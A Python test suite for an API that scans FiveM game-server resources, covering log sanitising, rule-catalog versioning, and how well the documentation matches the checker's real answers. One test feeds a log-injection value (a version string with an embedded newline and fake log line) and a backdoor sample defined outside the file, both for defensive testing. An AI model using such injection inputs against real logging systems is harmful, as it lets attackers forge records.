    def test_the_log_holds_counts_never_code_or_names(self):
        marker = "secret-marker-string"
        with self.assertLogs("rpforge", "INFO") as logs:
            self.ok([{"path": "fxmanifest.lua", "content": MANIFEST},
                     {"path": "server/private_name.lua", "content": BACKDOOR + f"-- {marker}\n"}],
                    client="mcp", client_version="1.2.0\nFAKE LOG LINE")
            self.refused(self.check([{"path": "private_name.png", "content": marker}], client="mcp"))
        line = next(m for m in logs.output if "checker.api.check " in m)
        self.assertRegex(line, r"client=mcp client_version=1\.2\.0FAKELOGLINE files=2 bytes=\d+ errors=1 warnings=0 "
                               r"info=0 duration_ms=\d+ rules=backdoor-remote-code$")
        refused = next(m for m in logs.output if "checker.api.refused" in m)
        self.assertIn("code=bad_input client=mcp", refused)
        for m in logs.output:
            self.assertNotIn(marker, m)
            self.assertNotIn("private_name", m)
            self.assertNotIn("\n", m)


class ApiVersionTest(unittest.TestCase):
    def test_the_version_pair_is_pinned_to_the_catalog(self):
        # The catalog changed when this fails. If a rule was added, removed or
        # now finds something else, bump CHECKER_VERSION; then pin both again.
        self.assertEqual((checker_api.CHECKER_VERSION, checker_api.RULES_VERSION), ("1.2.0", "3c801b667549"))
        self.assertRegex(checker_api.CHECKER_VERSION, r"^\d+\.\d+\.\d+$")

    def test_rules_version_follows_the_catalog(self):
        with mock.patch.dict(sc.RULES, {"x-new-rule": {"severity": "warning", "title": "t", "why": "w", "fix": "f"}}):
            self.assertNotEqual(checker_api._catalog_hash(), checker_api.RULES_VERSION)
        self.assertEqual(checker_api._catalog_hash(), checker_api.RULES_VERSION)


class DocTest(_Api):
    def test_the_reference_names_every_route_code_and_cap(self):
        doc = DOC.read_text()
        for needle in ("POST /api/v1/check", "GET /api/v1/rules", "GET /api/v1/check/health", "Retry-After",
                       *sorted({"bad_input", "payload_too_large", "rate_limited", "busy", "not_found",
                                "method_not_allowed", "forbidden", "internal_error"}),
                       *(f"`.{e}`" for e in sorted(checker_api.EXTENSIONS))):
            self.assertIn(needle, doc)
        self.assertIn(f"{sc.MAX_FILES} files", doc)
        self.assertIn(f"{rate_limit.checker_limiter.limit} checks an hour", doc)
        for word in ("AI checker", "guarantee", "verified", "we run your code"):
            self.assertNotIn(word.lower(), doc.lower())
        self.assertNotRegex(doc.lower(), r"\bsafe\b")

    def test_the_rules_that_need_the_whole_file_list_are_named_and_do_not_fire(self):
        doc = DOC.read_text()
        manifest = "fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client/missing.lua'\nfiles { 'img/*.png' }\n"
        body = self.ok([{"path": "fxmanifest.lua", "content": manifest}])
        self.assertEqual(body["findings"], [])
        for rule in ("manifest-file-missing", "manifest-pattern-matches-nothing"):
            self.assertIn(f"`{rule}`", doc)

    def test_the_native_rules_and_what_a_missing_script_does_to_them(self):
        manifest = "fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client/%s.lua'\nserver_script 'server.lua'\n"
        code = [{"path": "client/main.lua", "content": "SetTextProminent(true)\n"},
                {"path": "server.lua", "content": "PlayerPedId()\n"}]
        body = self.ok([{"path": "fxmanifest.lua", "content": manifest % "main"}, *code])
        self.assertEqual([(f["rule_id"], f["severity"], f["file"], f["line"]) for f in body["findings"]],
                         [("native-unknown", "error", "client/main.lua", 1), ("native-wrong-side", "error", "server.lua", 1)])
        # A pattern may name scripts this request does not carry, and one of them may define the name.
        body = self.ok([{"path": "fxmanifest.lua", "content": manifest % "*"}, *code])
        self.assertEqual([f["rule_id"] for f in body["findings"]], ["native-wrong-side"])
        self.assertTrue([n for n in body["notes"] if "not a FiveM native" in n], body["notes"])
        doc = DOC.read_text()
        self.assertIn("`native-unknown`", doc[:doc.index("## Changelog")])
        served = {r["rule_id"]: r["severity"] for r in self.client.get("/api/v1/rules").json()}   # MCP's list_rules
        self.assertEqual((served["native-unknown"], served["native-wrong-side"]), ("error", "error"))

    def test_the_two_answers_that_are_not_the_error_body_are_named(self):
        # "Every answer that is not a 200 has this body" was said without them.
        doc = DOC.read_text()
        slash = self.client.post("/api/v1/check/", json={"files": [{"path": "a.lua", "content": "print(1)"}]},
                                 follow_redirects=False)
        self.assertEqual((slash.status_code, slash.content), (307, b""))
        self.assertTrue(slash.headers["location"].endswith("/api/v1/check"), slash.headers["location"])
        followed = self.client.post("/api/v1/check/", json={"files": [{"path": "a.lua", "content": "print(1)"}]})
        self.assertEqual(followed.status_code, 200, followed.text)       # a POST keeps its body through the 307
        preflight = self.client.options("/api/v1/check", headers={"Origin": "https://elsewhere.example",
                                                                   "Access-Control-Request-Method": "POST"})
        self.assertEqual((preflight.status_code, preflight.text), (400, "Disallowed CORS origin"))
        for needle in ("`/api/v1/check/`", "`307`", "CORS preflight (`OPTIONS`)", "`400`", "`Disallowed CORS origin`",
                       "with three exceptions"):
            self.assertIn(needle, doc)
        # and those are all: a refusal by a route, the router or a middleware has the body
        for r in (self.client.get("/api/v1/nope"), self.client.get("/api/v1/check"), self.check([]),
                  self.client.post("/api/v1/check", content=b"{", headers={"Content-Type": "application/json"}),
                  self.client.post("/api/v1/check", json={"files": []}, headers={"Origin": "https://elsewhere.example"})):
            self.assertEqual(set(r.json()), {"error"}, r.text)

    def test_the_reference_says_how_long_an_api_check_waits_and_what_a_folder_name_does(self):
        doc = DOC.read_text()
        self.assertEqual(main.CHECKER_API_WAIT_SECONDS, 2.0)
        self.assertIn("cannot start within 2 seconds is answered with the 503", doc)
        self.assertIn("That folder's name is then taken as the resource's name", doc)
        for rule in ("save-resource-file-other-resource", "manifest-undeclared-dependency"):
            self.assertIn(f"`{rule}`", doc)

    def test_the_changelog_says_what_this_version_finds(self):
        # A client that pins checker_version or caches /rules by its ETag reads here what moved.
        doc = DOC.read_text()
        log = doc[doc.index("## Changelog"):]
        start = log.index(f"### {checker_api.CHECKER_VERSION}")
        end = log.find("\n### ", start + 4)
        entry = log[start:] if end == -1 else log[start:end]
        self.assertIn(f"`{checker_api.RULES_VERSION}`", entry)
        for rule in ("native-unknown", "native-wrong-side"):
            self.assertIn(f"`{rule}`", entry)
        for earlier in ("### 1.1.0", "### 1.0.0"):
            self.assertIn(earlier, log)
        # the samples answer with this version, as the curl examples above are checked to
        self.assertIn(f'"checker_version": "{checker_api.CHECKER_VERSION}"', doc)
        self.assertIn(f'"rules_version": "{checker_api.RULES_VERSION}"', doc)
        self.assertEqual(set(re.findall(r'"checker_version": "([^"]+)"', doc)), {checker_api.CHECKER_VERSION})

    def test_the_mcp_readmes_sample_answer_is_one_the_checker_gives(self):
        # The README once showed "game 'gtav' is not a game FXServer knows", a
        # message no version of the checker printed. Its sample finding is
        # held to the API's real answer for the same manifest line.
        readme = (REPO / "integrations" / "mcp" / "README.md").read_text(encoding="utf-8")
        sample = re.search(r"^fxmanifest\.lua:2 \[error\] .*$", readme, re.MULTILINE)
        self.assertIsNotNone(sample, "the README shows a finding on fxmanifest.lua:2")
        body = self.ok([{"path": "fxmanifest.lua", "content": "fx_version 'cerulean'\ngame 'gtav'\n"}])
        (f,) = body["findings"]

        def sentence(text):          # integrations/mcp/src/format.ts sentence()
            return text if text.endswith((".", "!", "?", "…")) else text + "."
        self.assertEqual(sample.group(0), f"{f['file']}:{f['line']} [{f['severity']}] {f['rule_id']} — "
                                          f"{sentence(f['message'])} Hint: {sentence(f['hint'])}")

    def test_the_curl_examples_answer_as_documented(self):
        doc = DOC.read_text()
        bodies = [json.loads(b) for b in re.findall(r"curl[^\n]*/api/v1/check[^\n]*\\\n\s+-H [^\n]+\\\n\s+-d '([^']+)'", doc)]
        self.assertGreaterEqual(len(bodies), 2, "the reference has the check examples")
        for body in bodies:
            r = self.client.post("/api/v1/check", json=body)
            self.assertEqual(r.status_code, 200, r.text)
        # the example with a backdoor finds it on the line the reference says
        example = next(b for b in bodies if any("PerformHttpRequest" in f["content"] for f in b["files"]))
        hit = next(f for f in self.client.post("/api/v1/check", json=example).json()["findings"]
                   if f["rule_id"] == "backdoor-remote-code")
        self.assertIn(f'"line": {hit["line"]}', doc)


if __name__ == "__main__":
    unittest.main(verbosity=1)
